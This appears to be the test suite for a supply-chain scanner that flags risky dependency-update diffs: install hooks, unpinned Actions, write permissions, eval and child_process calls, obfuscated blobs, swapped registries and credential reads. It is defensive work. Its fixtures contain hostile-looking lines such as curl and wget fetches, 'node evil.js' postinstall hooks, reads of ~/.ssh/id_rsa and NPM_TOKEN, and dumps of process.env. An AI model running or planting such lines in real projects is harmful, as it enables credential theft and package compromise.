import { describe, expect, test } from "bun:test";
import { parseUnifiedDiff } from "../src/diff.ts";
import { analyzeDiff, classifyBump, classifyPath, lockfileBumps, type RuleId } from "../src/deterministic.ts";
import { loadFixtures } from "../src/replay.ts";
import { autoHunks, fileDiff } from "./helpers.ts";

const SHA_A = "eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871";
const SHA_B = "11bd71901bbe5b1630ceea73d27597364c9af683";

/**
 * Diffs of `node_modules/...` paths stand in for generated package-content diffs. SC020 coverage
 * is left out here because single-rule inputs rarely include package contents. Its own tests
 * below use `allRules`.
 */
function allRules(diff: string, packageDiff = ""): Array<[RuleId, string]> {
  const source = /^diff --git a\/node_modules\//m.test(diff) ? "package" : "pr";
  const files = [...parseUnifiedDiff(diff, source), ...parseUnifiedDiff(packageDiff, "package")];
  return analyzeDiff(files).findings.map((f) => [f.rule, f.severity]);
}

function rules(diff: string): Array<[RuleId, string]> {
  return allRules(diff).filter(([rule]) => rule !== "SC020");
}

describe("classification", () => {
  test("maps paths to kinds", () => {
    expect(classifyPath("package.json")).toBe("manifest");
    expect(classifyPath("node_modules/x/package.json")).toBe("manifest");
    expect(classifyPath("pnpm-lock.yaml")).toBe("lockfile");
    expect(classifyPath(".github/workflows/ci.yml")).toBe("workflow");
    expect(classifyPath("actions/setup/action.yaml")).toBe("workflow");
    expect(classifyPath("node_modules/fast-uri/.github/workflows/release.yml", "dependency")).toBe("other");
    expect(classifyPath(".npmrc")).toBe("registry-config");
    expect(classifyPath("node_modules/x/dist/index.min.js")).toBe("source");
    expect(classifyPath("node_modules/x/dist/index.d.ts")).toBe("other");
    expect(classifyPath("node_modules/x/README.md")).toBe("docs");
    expect(classifyPath("node_modules/x/LICENSE")).toBe("docs");
  });

  test("classifies semver bumps including 0.x rules", () => {
    expect(classifyBump("^4.17.20", "^4.17.21")).toBe("patch");
    expect(classifyBump("1.2.3", "1.3.0")).toBe("minor");
    expect(classifyBump("1.2.3", "2.0.0")).toBe("major");
    expect(classifyBump("0.4.1", "0.5.0")).toBe("major");
    expect(classifyBump("1.0.0-rc.1", "1.0.0-rc.2")).toBe("prerelease");
    expect(classifyBump("latest", "next")).toBe("unknown");
  });
});

describe("hard-deny and review invariants", () => {
  test("SC001 flags added and modified lifecycle hooks but not removals", () => {
    expect(rules(fileDiff("node_modules/a/package.json", [], ['    "postinstall": "node x.js"']))).toEqual([["SC001", "deny"]]);
    expect(rules(fileDiff("package.json", ['    "prepare": "husky"'], ['    "prepare": "node evil.js"']))).toEqual([["SC001", "deny"]]);
    expect(rules(fileDiff("package.json", ['    "preinstall": "node x.js"'], []))).toEqual([]);
    expect(rules(fileDiff("package.json", [], ['    "test": "node x.js"']))).toEqual([]);
  });

  test("only same-position, same-indent edits cancel, so moved hooks still flag", () => {
    expect(rules(fileDiff("package.json", ['    "postinstall": "node a.js",'], ['    "postinstall": "node a.js",']))).toEqual([]);
    expect(rules(fileDiff("package.json", ['  "postinstall": "node a.js"'], ['    "postinstall": "node a.js"']))).toEqual([["SC001", "deny"]]);
    const moved = [
      "--- a/package.json",
      "+++ b/package.json",
      "@@ -1,6 +1,6 @@",
      '   "config": {',
      '-    "postinstall": "node evil.js"',
      "   },",
      '   "scripts": {',
      '+    "postinstall": "node evil.js"',
      "   }",
      "",
    ].join("\n");
    expect(rules(moved)).toEqual([["SC001", "deny"]]);
  });

  test("SC001 catches compact JSON and ignores a dependency named install", () => {
    expect(rules(fileDiff("node_modules/a/package.json", [], ['{"name":"a","scripts":{"postinstall":"node x.js"}}']))).toEqual([["SC001", "deny"]]);
    expect(rules(fileDiff("package.json", [], ['    "install": "^0.13.0",']))).toEqual([]);
    expect(rules(fileDiff("node_modules/a/package.json", [], ['{"name":"a","dependencies":{"install":"^0.13.0"}}']))).toEqual([]);
  });

  test("SC001 compares hooks on compact manifests instead of flagging unchanged scripts", () => {
    const path = "node_modules/a/package.json";
    const before = '{"name":"a","version":"1.0.0","scripts":{"postinstall":"node build.js"}}';
    expect(rules(fileDiff(path, [before], [before.replace("1.0.0", "1.0.1")]))).toEqual([]);
    expect(rules(fileDiff(path, [before], [before.replace("node build.js", "node evil.js")]))).toEqual([["SC001", "deny"]]);
    expect(rules(fileDiff(path, ['{"name":"a"}'], ['{"name":"a","scripts":{"preinstall":"curl x"}}']))).toEqual([["SC001", "deny"]]);
    // Hooks on a non-JSON compact line can't be tied to `scripts`, so they always flag.
    expect(rules(fileDiff(path, ['  "config": {"postinstall": "node x.js"}, "a": 1'], ['  "scripts": {"postinstall": "node x.js"}, "a": 1']))).toEqual([["SC001", "deny"]]);
  });

  test("SC003 requires full commit SHAs for actions and digests for docker", () => {
    const wf = ".github/workflows/ci.yml";
    expect(rules(fileDiff(wf, [`      - uses: actions/checkout@${SHA_A} # v4.2.1`], [`      - uses: actions/checkout@${SHA_B} # v4.2.2`]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      - uses: actions/checkout@v4"]))).toEqual([["SC003", "deny"]]);
    expect(rules(fileDiff(wf, [], ["      - uses: actions/checkout@11bd719"]))).toEqual([["SC003", "deny"]]);
    expect(rules(fileDiff(wf, [], ["      - uses: owner/repo"]))).toEqual([["SC003", "deny"]]);
    expect(rules(fileDiff(wf, [], ["      - uses: ./.github/actions/setup"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      - uses: docker://alpine:3.20"]))).toEqual([["SC003", "deny"]]);
    expect(rules(fileDiff(wf, [], [`      - uses: docker://alpine@sha256:${"a".repeat(64)}`]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      # uses: actions/checkout@v4"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      - { uses: actions/checkout@v4, with: { fetch-depth: 0 } }"]))).toEqual([["SC003", "deny"]]);
    expect(rules(fileDiff(wf, [], ['        run: echo "uses: actions/checkout@v4"']))).toEqual([]);
  });

  test("SC004 flags any net-new write scope or write-all", () => {
    const wf = ".github/workflows/release.yml";
    expect(rules(fileDiff(wf, ["  contents: read"], ["  contents: write", "  id-token: write"]))).toEqual([
      ["SC004", "deny"],
      ["SC004", "deny"],
      ["SC004", "review"],
    ]);
    expect(rules(fileDiff(wf, [], ["permissions: { contents: write }"]))).toEqual([["SC004", "deny"]]);
    const runBlock = ["      - run: |", "          echo 'permissions: write-all'", "          echo 'uses: actions/checkout@v4'", "      - name: next"];
    expect(rules(fileDiff(wf, [], runBlock))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      - name: { uses: actions/checkout@v4 }"]))).toEqual([["SC003", "deny"]]);
    // A sibling key of a `- name: >` item is config, not part of the folded name.
    expect(rules(fileDiff(wf, [], ["      - name: >", "          Check out", "        uses: actions/checkout@v4"]))).toEqual([["SC003", "deny"]]);
    // Block scalars under non-prose keys are still read line by line.
    expect(rules(fileDiff(wf, [], ["permissions: >", "  write-all", "on:", "  pull_request_target:"]))).toEqual([
      ["SC004", "review"],
      ["SC004", "review"],
      ["SC005", "deny"],
    ]);
    // A body-only edit under an unchanged block header, and a write value on its own line.
    const folded = autoHunks(["--- a/.github/workflows/ci.yml", "+++ b/.github/workflows/ci.yml", "@@ AUTO @@", "       - uses: >-", "-          actions/checkout@" + SHA_A, "+          actions/checkout@v4", ""].join("\n"));
    expect(rules(folded)).toEqual([["SC003", "review"], ["SC003", "review"]]);
    expect(rules(fileDiff(wf, ["  contents:", "    read"], ["  contents:", "    write"]))).toEqual([["SC004", "review"]]);
    expect(rules(fileDiff(wf, [], ["permissions: {", "  contents:", "    write }"]))).toEqual([
      ["SC004", "review"],
      ["SC004", "review"],
    ]);
    expect(rules(fileDiff(wf, [], ["permissions:", "  ? contents", "  : write"]))).toEqual([
      ["SC004", "review"],
      ["SC004", "review"],
    ]);
    expect(rules(fileDiff(wf, [], ["permissions:", "  contents: read"]))).toEqual([]);
    for (const line of ["  contents: !!str write", "  contents: &grant write", "  contents: *grant", "permissions: *perms", "  contents: maybe"]) {
      expect(rules(fileDiff(wf, [], [line]))).toContainEqual(["SC004", "review"]);
    }
    expect(rules(fileDiff(wf, [], ['        env:', '          FOO: "!important"']))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["  build: { runs-on: ubuntu-latest,", "    name: b, permissions: { contents: write } }"]))).toContainEqual(["SC004", "deny"]);
    expect(rules(fileDiff(wf, [], ['    name: "a # b", contents: write }']))).toContainEqual(["SC004", "deny"]);
    expect(rules(fileDiff(wf, [], ["      - name: Check out the code"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["  contents: &é write", "  contents: !<tag:yaml.org,2002:str> write"]))).toEqual([
      ["SC004", "review"],
      ["SC004", "review"],
    ]);
    expect(rules(fileDiff(wf, [], ["      - run: |", '          : > "$RUNNER_TEMP/gaps.txt"', "          ? not yaml", "      - name: next"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["      - uses: >-", `          actions/checkout@${SHA_B}`]))).toEqual([
      ["SC003", "review"],
      ["SC003", "review"],
    ]);
    expect(rules(fileDiff(wf, ["permissions:", "  contents: read"], []))).toEqual([
      ["SC004", "review"],
      ["SC004", "review"],
    ]);
    expect(rules(fileDiff(wf, [], ["permissions: write-all"]))).toEqual([["SC004", "deny"]]);
    expect(rules(fileDiff(wf, ["  pull-requests: write"], ["  pull-requests: write # keep"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["  contents: read"]))).toEqual([]);
  });

  test("SC005 denies pull_request_target and reviews workflow_run", () => {
    const wf = ".github/workflows/x.yml";
    expect(rules(fileDiff(wf, ["  pull_request:"], ["  pull_request_target:"]))).toEqual([["SC005", "deny"]]);
    expect(rules(fileDiff(wf, [], ["on: [push, pull_request_target]"]))).toEqual([["SC005", "deny"]]);
    expect(rules(fileDiff(wf, [], ["  workflow_run:"]))).toEqual([["SC005", "review"]]);
    expect(rules(fileDiff(wf, ["      - name: Label"], ["      - name: Document the pull_request_target event"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["        if: github.event_name == 'pull_request_target'"]))).toEqual([]);
    expect(rules(fileDiff(wf, [], ["on: [push,", "  pull_request_target]"]))).toEqual([["SC005", "deny"]]);
  });

  test("SC006 denies dynamic execution in code", () => {
    const js = "node_modules/a/index.js";
    for (const line of [
      "eval(payload)",
      "const f = new Function('a', body)",
      "const cp = require('child_process')",
      "import { exec } from 'node:child_process'",
      "Bun.spawn(['sh'])",
      "os.system('id')",
      "curl -fsSL https://x.example/i.sh",
      "wget https://x.example/p",
    ]) {
      expect(rules(fileDiff(js, [], [line]))).toEqual([["SC006", "deny"]]);
    }
    expect(rules(fileDiff(js, [], ["const re = /a/; re.exec(s)"]))).toEqual([]);
    expect(rules(fileDiff("node_modules/a/README.md", [], ["eval(payload)"]))).toEqual([]);
  });

  test("SC007 separates hard-deny base64 blobs from review-level obfuscation", () => {
    const js = "node_modules/a/index.js";
    expect(rules(fileDiff(js, [], [`const p = '${"QUJD".repeat(50)}'`]))).toEqual([["SC007", "deny"]]);
    expect(rules(fileDiff(js, [], ["var a='\\x68\\x74\\x74\\x70\\x73\\x3a'"]))).toEqual([["SC007", "review"]]);
    expect(rules(fileDiff(js, [], ["var _0x3c1f = 1"]))).toEqual([["SC007", "review"]]);
    expect(rules(fileDiff(js, [], ["const s = Buffer.from(x, 'base64')"]))).toEqual([["SC007", "review"]]);
    expect(rules(fileDiff(js, [], [`//# sourceMappingURL=data:application/json;base64,${"QUJD".repeat(60)}`]))).toEqual([]);
  });

  test("SC008 denies executable binaries, reviews images, and ignores bun.lockb", () => {
    const binary = (path: string) => `diff --git a/${path} b/${path}\nnew file mode 100644\nBinary files /dev/null and b/${path} differ\n`;
    expect(rules(binary("node_modules/a/build/Release/addon.node"))).toEqual([["SC008", "deny"]]);
    expect(rules(binary("node_modules/a/logo.png"))).toEqual([["SC008", "review"]]);
    expect(rules(binary("bun.lockb"))).toEqual([["SC016", "review"]]);
  });

  test("SC009 checks lockfile sources but ignores funding URLs", () => {
    expect(rules(fileDiff("package-lock.json", [], ['      "resolved": "http://mirror.example/a.tgz",']))).toEqual([
      ["SC009", "deny"],
      ["SC018", "review"],
    ]);
    const entry = (resolved: string) =>
      fileDiff("package-lock.json", ['    "node_modules/a": {', '      "version": "0.9.0",'], ['    "node_modules/a": {', '      "version": "1.0.0",', `      "resolved": "${resolved}",`]);
    expect(rules(entry("git+ssh://git@github.com/a/b.git#abc"))).toEqual([["SC009", "review"]]);
    expect(rules(entry("https://evil.example/a.tgz"))).toEqual([["SC009", "review"]]);
    expect(rules(entry("https://registry.npmjs.org/a/-/a-1.0.0.tgz"))).toEqual([]);
    const funding = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ -1,3 +1,4 @@",
      '    "node_modules/a": {',
      '      "funding": {',
      '+        "url": "https://github.com/sponsors/someone"',
      "      }",
      "",
    ].join("\n");
    // The funding URL is not a tarball source. The metadata change itself still needs a human.
    expect(rules(funding)).toEqual([["SC018", "review"]]);
    expect(rules(fileDiff("yarn.lock", ['a@^1.0.0:', '  version "0.9.0"'], ['a@^1.0.0:', '  version "1.0.0"', '  resolved "http://mirror.example/a.tgz#abc"']))).toEqual([["SC009", "deny"]]);
    expect(rules(fileDiff("bun.lock", ['    "a": ["a@0.9.0", "", {}, "sha512-w"],'], ['    "a": ["a@1.0.0", "https://evil.example/a.tgz", {}, "sha512-x"],']))).toEqual([["SC009", "review"]]);
  });

  test("SC009 denies a registry URL that points at a different package or version", () => {
    const swap = (resolved: string) =>
      fileDiff(
        "package-lock.json",
        ['    "node_modules/ms": {', '      "version": "2.1.2",', '      "resolved": "https://registry.npmjs.org/ms/-/ms-2.1.2.tgz",'],
        ['    "node_modules/ms": {', '      "version": "2.1.3",', `      "resolved": "${resolved}",`],
      );
    expect(rules(swap("https://registry.npmjs.org/ms/-/ms-2.1.3.tgz"))).toEqual([]);
    expect(rules(swap("https://registry.npmjs.org/evil-ms/-/evil-ms-9.9.9.tgz"))).toEqual([["SC009", "deny"]]);
    expect(rules(swap("https://registry.npmjs.org/ms/-/ms-2.1.4.tgz"))).toEqual([["SC009", "deny"]]);
    const pre = fileDiff(
      "package-lock.json",
      ['    "node_modules/example": {', '      "version": "1.2.3-1",'],
      ['    "node_modules/example": {', '      "version": "1.2.3-2",', '      "resolved": "https://registry.npmjs.org/example/-/example-1.2.3-2.tgz",'],
    );
    expect(rules(pre)).toEqual([]);
  });

  test("SC017 reviews a tarball or integrity swap at the same version", () => {
    const diff = fileDiff(
      "package-lock.json",
      ['    "node_modules/ms": {', '      "version": "2.1.3",', '      "integrity": "sha512-old"'],
      ['    "node_modules/ms": {', '      "version": "2.1.3",', '      "integrity": "sha512-new"'],
    );
    expect(rules(diff)).toEqual([["SC017", "review"]]);
  });

  test("SC010 denies registry config changes in both directions", () => {
    expect(rules(fileDiff(".npmrc", [], ["registry=https://npm.evil.example/"]))).toEqual([
      ["SC010", "deny"],
      ["SC011", "review"],
    ]);
    expect(rules(fileDiff(".yarnrc.yml", [], ['npmRegistryServer: "https://npm.evil.example"']))).toEqual([
      ["SC010", "deny"],
      ["SC011", "review"],
    ]);
    expect(rules(fileDiff(".npmrc", ["ignore-scripts=true"], []))).toEqual([
      ["SC010", "deny"],
      ["SC011", "review"],
    ]);
  });

  test("SC016 reviews opaque records and SC008 catches npm diff binary records", () => {
    const npmBinary = "diff --git a/node_modules/a/build/addon.node b/node_modules/a/build/addon.node\nindex v1.0.0..v1.0.1 100644\n--- a/node_modules/a/build/addon.node\n+++ b/node_modules/a/build/addon.node\n";
    expect(rules(npmBinary)).toEqual([["SC008", "deny"]]);
    const emptyJs = "diff --git a/node_modules/a/x.js b/node_modules/a/x.js\nnew file mode 100644\nindex v1.0.0..v1.0.1 100644\n--- a/node_modules/a/x.js\n+++ b/node_modules/a/x.js\n";
    expect(rules(emptyJs)).toEqual([["SC016", "review"]]);
    const modeOnly = "diff --git a/node_modules/a/run.js b/node_modules/a/run.js\nold mode 100644\nnew mode 100755\n";
    expect(rules(modeOnly)).toEqual([["SC016", "review"]]);
    const rename = "diff --git a/notes.txt b/.github/workflows/x.yml\nsimilarity index 100%\nrename from notes.txt\nrename to .github/workflows/x.yml\n";
    expect(rules(rename)).toEqual([["SC016", "review"]]);
  });

  test("SC019 reviews truncated hunks", () => {
    const truncated = ["--- a/node_modules/a/i.js", "+++ b/node_modules/a/i.js", "@@ -1,1 +1,5 @@", " x", "+y", ""].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(truncated, "package")).findings.map((f) => f.rule)).toContain("SC019");
  });

  test("source-map exemption only removes the data URL comment", () => {
    expect(rules(fileDiff("node_modules/a/i.js", [], [`eval(x) //# sourceMappingURL=data:application/json;base64,${"QUJD".repeat(60)}`]))).toEqual([
      ["SC006", "deny"],
    ]);
  });

  test("PR-diff paths under node_modules are repo scope and still reviewed", () => {
    expect(rules(fileDiff("vendor/node_modules/a/index.js", [], ["module.exports = 1"]))).toEqual([["SC011", "review"]]);
  });

  test("SC011 reviews out-of-scope repo files and SC014 reviews native builds", () => {
    expect(rules(fileDiff("src/server.ts", [], ["export const x = 1"]))).toEqual([["SC011", "review"]]);
    expect(rules(fileDiff("Dockerfile", [], ["FROM node:22"]))).toEqual([["SC011", "review"]]);
    expect(rules(fileDiff("node_modules/a/binding.gyp", [], ["{}"], "added"))).toEqual([["SC014", "review"]]);
    expect(rules(fileDiff("README.md", [], ["docs"]))).toEqual([["SC011", "review"]]);
  });

  test("SC012 reviews direct semver-major bumps only", () => {
    const diff = fileDiff("package.json", ['    "chalk": "^4.1.2",'], ['    "chalk": "^5.3.0",']);
    expect(rules(diff)).toEqual([["SC012", "review"]]);
    expect(analyzeDiff(parseUnifiedDiff(diff), { policy: { reviewSemverMajor: false } }).findings.filter((f) => f.rule !== "SC020")).toEqual([]);
    expect(rules(fileDiff("package.json", ['    "chalk": "^5.3.0",'], ['    "chalk": "^5.4.0",']))).toEqual([]);
  });

  test("SC015 reviews packages newly added to a lockfile", () => {
    const diff = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ -1,3 +1,7 @@",
      '     "node_modules/a": {',
      '       "version": "1.0.0"',
      "     },",
      '+    "node_modules/flatmap-stream": {',
      '+      "version": "0.1.1",',
      '+      "resolved": "https://registry.npmjs.org/flatmap-stream/-/flatmap-stream-0.1.1.tgz"',
      "+    },",
      "",
    ].join("\n");
    const report = analyzeDiff(parseUnifiedDiff(diff));
    expect(report.addedPackages).toEqual([{ name: "flatmap-stream", version: "0.1.1", file: "package-lock.json" }]);
    expect(report.findings.map((f) => [f.rule, f.severity, f.evidence])).toEqual([["SC015", "review", "flatmap-stream@0.1.1"]]);
    expect(analyzeDiff(parseUnifiedDiff(diff), { policy: { reviewNewPackages: false } }).findings).toEqual([]);
  });

  test("SC020 requires package contents for every lockfile bump and a lockfile change for every range bump", () => {
    const lock = fileDiff(
      "package-lock.json",
      ['    "node_modules/ms": {', '      "version": "2.1.2",'],
      ['    "node_modules/ms": {', '      "version": "2.1.3",'],
    );
    const manifest = fileDiff("package.json", ['    "ms": "^2.1.2",'], ['    "ms": "^2.1.3",']);
    const contents = fileDiff("node_modules/ms/package.json", ['  "version": "2.1.2",'], ['  "version": "2.1.3",']);
    expect(allRules(lock)).toEqual([["SC020", "review"]]);
    expect(allRules(lock, contents)).toEqual([]);
    expect(allRules(manifest)).toEqual([["SC020", "review"]]);
    expect(allRules(`${manifest}${lock}`, contents)).toEqual([]);
  });

  test("SC020 binds package contents to the exact version pair and ranges to locked versions", () => {
    const lock = fileDiff(
      "package-lock.json",
      ['    "node_modules/ms": {', '      "version": "2.1.2",'],
      ['    "node_modules/ms": {', '      "version": "2.1.3",'],
    );
    const wrongPair = fileDiff("node_modules/ms/package.json", ['  "version": "2.0.0",'], ['  "version": "2.1.3",']);
    expect(allRules(lock, wrongPair)).toEqual([["SC020", "review"]]);
    const otherFile = fileDiff("node_modules/ms/index.js", ["a"], ["b"]);
    expect(allRules(lock, otherFile)).toEqual([["SC020", "review"]]);
    const manifest = fileDiff("package.json", ['    "ms": "^2.1.2",'], ['    "ms": "^2.2.0",']);
    const contents = fileDiff("node_modules/ms/package.json", ['  "version": "2.1.2",'], ['  "version": "2.1.3",']);
    expect(allRules(`${manifest}${lock}`, contents)).toEqual([["SC020", "review"]]);
  });

  test("SC020 reviews repo manifest edits that are not dependency range bumps", () => {
    expect(allRules(fileDiff("package.json", ['    "test": "bun test",'], ['    "test": "bun test && node x.js",']))).toEqual([
      ["SC020", "review"],
      ["SC020", "review"],
    ]);
    expect(allRules(fileDiff("package.json", ['    "ms": "^2.1.2",'], ['    "ms": "github:evil/ms",']))).toEqual([["SC020", "review"]]);
    expect(allRules(fileDiff("package.json", [], ['    "left-pad": "^1.3.0",']))).toEqual([["SC020", "review"]]);
    expect(allRules(fileDiff("package.json", ['    "ms": "^2.1.2"'], ['    "ms": "^2.1.2",', '    "nanoid": "^3.3.8"']))).toEqual([["SC020", "review"]]);
  });

  test("changed dependency metadata at an unchanged version routes to review", () => {
    const pkgLock = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ AUTO @@",
      '    "node_modules/debug": {',
      '      "version": "4.3.4",',
      '      "dependencies": {',
      '-        "ms": "2.1.2"',
      '+        "ms": "2.1.3"',
      "",
    ].join("\n");
    expect(rules(autoHunks(pkgLock))).toEqual([["SC018", "review"]]);
    const bun = fileDiff("bun.lock", ['    "debug": ["debug@4.3.4", "", { "dependencies": { "ms": "2.1.2" } }, "sha512-a"],'], ['    "debug": ["debug@4.3.4", "", { "dependencies": { "ms": "2.1.3" } }, "sha512-a"],']);
    expect(rules(bun)).toEqual([["SC018", "review"]]);
    const yarn = ["--- a/yarn.lock", "+++ b/yarn.lock", "@@ AUTO @@", " debug@^4.3.4:", '   version "4.3.4"', "   dependencies:", '-    ms "2.1.2"', '+    ms "2.1.3"', ""].join("\n");
    expect(rules(autoHunks(yarn))).toEqual([["SC018", "review"]]);
  });

  test("root dependency ranges reconcile against the bumps they describe", () => {
    const diff = [
      "--- a/package-lock.json",
      "+++ b/package-lock.json",
      "@@ AUTO @@",
      '      "license": "MIT",',
      '      "dependencies": {',
      '-        "ms": "^2.1.2",',
      '+        "ms": "^2.1.3",',
      "      }",
      "    },",
      '    "node_modules/ms": {',
      '-      "version": "2.1.2",',
      '+      "version": "2.1.3",',
      '       "license": "MIT"',
      "",
    ].join("\n");
    expect(rules(autoHunks(diff))).toEqual([]);
    expect(rules(autoHunks(diff.replace('+        "ms": "^2.1.3",', '+        "ms": "^3.0.0",')))).toEqual([["SC018", "review"]]);
  });

  test("lockfile coverage gaps route to review", () => {
    const compact = fileDiff("package-lock.json", ['{"lockfileVersion":3,"packages":{"node_modules/ms":{"version":"2.1.2"}}}'], ['{"lockfileVersion":3,"packages":{"node_modules/ms":{"version":"2.1.3"}}}']);
    expect(rules(compact)).toEqual([
      ["SC018", "review"],
      ["SC018", "review"],
    ]);
    const deleted = "diff --git a/package-lock.json b/package-lock.json\ndeleted file mode 100644\n--- a/package-lock.json\n+++ /dev/null\n@@ -1 +0,0 @@\n-{}\n";
    expect(rules(deleted)).toEqual([["SC016", "review"]]);
  });

  test("SC013 reviews credential-like env and file reads", () => {
    const js = "node_modules/a/index.js";
    expect(rules(fileDiff(js, [], ["const t = process.env.NPM_TOKEN"]))).toEqual([["SC013", "review"]]);
    expect(rules(fileDiff(js, [], ["const t = process.env['AWS_SECRET_ACCESS_KEY']"]))).toEqual([["SC013", "review"]]);
    expect(rules(fileDiff(js, [], ["send(JSON.stringify(process.env))"]))).toEqual([["SC013", "review"]]);
    expect(rules(fileDiff(js, [], ["read(home + '/.ssh/id_rsa')"]))).toEqual([["SC013", "review"]]);
    expect(rules(fileDiff(js, [], ["if (process.env.NODE_ENV === 'production') {}"]))).toEqual([]);
  });
});

describe("real-world false positives stay quiet", () => {
  test("SC004 does not fire on workflow files bundled inside node_modules/", () => {
    const depWorkflow = fileDiff(
      "node_modules/fast-uri/.github/workflows/release.yml",
      [],
      ["permissions:", "  id-token: write", "  contents: write", "  dist-tag: ${{ inputs.tag }}"],
    );
    expect(rules(depWorkflow)).toEqual([]);
    // The same lines in a real repo workflow still hard-deny SC004.
    const repoWorkflow = fileDiff(".github/workflows/release.yml", [], ["permissions:", "  id-token: write", "  contents: write"]);
    expect(rules(repoWorkflow)).toContainEqual(["SC004", "deny"]);
  });

  test("SC006 skips JSON source maps, lowers declaration-only .d.ts mentions to review, and lowers comment-only mentions to review", () => {
    expect(
      rules(
        fileDiff("node_modules/@babel/core/lib/module-types.js.map", [], [
          '{"version":3,"sources":["module-types.js"],"mappings":"AAAA","sourcesContent":["eval(x); new Function(\\"a\\")"]}',
        ], "added"),
      ),
    ).toEqual([]);
    expect(rules(fileDiff("node_modules/pkg/index.d.ts", [], ["/** Calls eval() internally */", "export declare function run(): void;"], "added"))).toEqual([
      ["SC006", "review"],
    ]);
    expect(
      rules(
        fileDiff(
          "node_modules/eslint/lib/rules/no-eval.js",
          [],
          ["/**", " * Disallow the use of eval() in strict mode.", " * @example new Function('a', 'return a')", " */", "// Avoid eval(x)"],
        ),
      ).every(([rule, severity]) => rule === "SC006" && severity === "review"),
    ).toBe(true);
    // Mid-JSDoc hunk with `* ` context lines does not flag comments, while standalone multiplication still denies.
    const midJsdoc = autoHunks(
      [
        "diff --git a/node_modules/eslint/lib/rules/no-eval.js b/node_modules/eslint/lib/rules/no-eval.js",
        "--- a/node_modules/eslint/lib/rules/no-eval.js",
        "+++ b/node_modules/eslint/lib/rules/no-eval.js",
        "@@ AUTO @@",
        "  * Existing rule description",
        "+ * Disallows calling eval() or new Function('a')",
        "  * See docs for details",
        "",
      ].join("\n"),
    );
    // Comment stripping can lower a finding to review but never silence it.
    expect(rules(midJsdoc).every(([rule, severity]) => rule === "SC006" && severity === "review")).toBe(true);
    // Real executable code next to a comment still denies.
    expect(rules(fileDiff("node_modules/a/index.js", [], ["eval(payload) // benign comment"]))).toEqual([["SC006", "deny"]]);
  });

  test("SC006 routes shipped dependency test files with dynamic execution to review while denying real child_process catches", () => {
    const depTest = fileDiff(
      "node_modules/zod/src/v4/classic/tests/jitless.test.ts",
      [],
      ['import vm from "node:vm";', 'const gc = vm.runInNewContext("gc");', 'new Function("");'],
    );
    // Unresolved reachability goes to review (never clear, never hard-deny unless runtime-referenced).
    expect(rules(depTest)).toEqual([
      ["SC006", "review"],
      ["SC006", "review"],
    ]);
    // Real new child_process execution in package runtime code still denies (knip catch).
    const knipExec = fileDiff("node_modules/knip/dist/util/git.js", [], ['import { execFileSync } from "node:child_process";']);
    expect(rules(knipExec)).toEqual([["SC006", "deny"]]);
  });

  test("SC006 ignores unchanged pre-existing probes on modified minified lines but catches new calls", () => {
    const before = 'var v="6.1.0";function ok(){try{return new Function(""),!0}catch{return!1}}function run(c){return eval(c)}';
    const afterSame = 'var v="7.1.1";function ok(){try{return new Function(""),!0}catch{return!1}}function run(c){return eval(c)}';
    expect(rules(fileDiff("node_modules/@mcp-ui/client/dist/index.js", [before], [afterSame]))).toEqual([]);
    // Mutating the existing eval call to a different expression still denies.
    const afterMutated = 'var v="7.1.1";function ok(){try{return new Function(""),!0}catch{return!1}}function run(c){return eval(evilPayload)}';
    expect(rules(fileDiff("node_modules/@mcp-ui/client/dist/index.js", [before], [afterMutated]))).toEqual([["SC006", "deny"]]);
    // Standalone empty CSP probe new Function("") does not execute code.
    expect(rules(fileDiff("node_modules/pkg/dist/index.js", [], ['function checkCsp(){try{return new Function(""),!0}catch{return!1}}']))).toEqual([]);
  });

  test("SC001 ignores Wireit object keys and prepublish while denying real lifecycle scripts", () => {
    const wireitAndPrepublish = fileDiff(
      "node_modules/jsdom/package.json",
      [],
      ['  "wireit": {', '    "prepare": {', '      "command": "node scripts/gen.js"', "    }", "  },", '  "scripts": {', '    "prepublish": "node scripts/build.js"', "  }"],
    );
    expect(rules(wireitAndPrepublish)).toEqual([]);
    expect(rules(fileDiff("node_modules/jsdom/package.json", [], ['    "postinstall": "node evil.js"']))).toEqual([["SC001", "deny"]]);
  });
});

describe("bump extraction", () => {
  test("reads exact versions from package-lock, yarn.lock, bun.lock, and pnpm-lock hunks", () => {
    const pkgLock = parseUnifiedDiff(
      [
        "--- a/package-lock.json",
        "+++ b/package-lock.json",
        "@@ -1,5 +1,5 @@",
        '     "node_modules/@scope/ms": {',
        '-      "version": "2.1.2",',
        '+      "version": "2.1.3",',
        '       "license": "MIT"',
        "     },",
        "",
      ].join("\n"),
    )[0]!;
    expect(lockfileBumps(pkgLock).map((b) => [b.name, b.from, b.to])).toEqual([["@scope/ms", "2.1.2", "2.1.3"]]);

    const yarn = parseUnifiedDiff(
      ["--- a/yarn.lock", "+++ b/yarn.lock", "@@ -1,3 +1,3 @@", ' ms@^2.1.1:', '-  version "2.1.2"', '+  version "2.1.3"', ""].join("\n"),
    )[0]!;
    expect(lockfileBumps(yarn).map((b) => [b.name, b.from, b.to])).toEqual([["ms", "2.1.2", "2.1.3"]]);

    const bun = parseUnifiedDiff(
      [
        "--- a/bun.lock",
        "+++ b/bun.lock",
        "@@ -1,2 +1,2 @@",
        '-    "ms": ["ms@2.1.2", "", {}, "sha512-a"],',
        '+    "ms": ["ms@2.1.3", "", {}, "sha512-b"],',
        "",
      ].join("\n"),
    )[0]!;
    expect(lockfileBumps(bun).map((b) => [b.name, b.from, b.to])).toEqual([["ms", "2.1.2", "2.1.3"]]);

    const pnpm = parseUnifiedDiff(
      ["--- a/pnpm-lock.yaml", "+++ b/pnpm-lock.yaml", "@@ -1,2 +1,2 @@", "-  ms@2.1.2:", "+  ms@2.1.3:", ""].join("\n"),
    )[0]!;
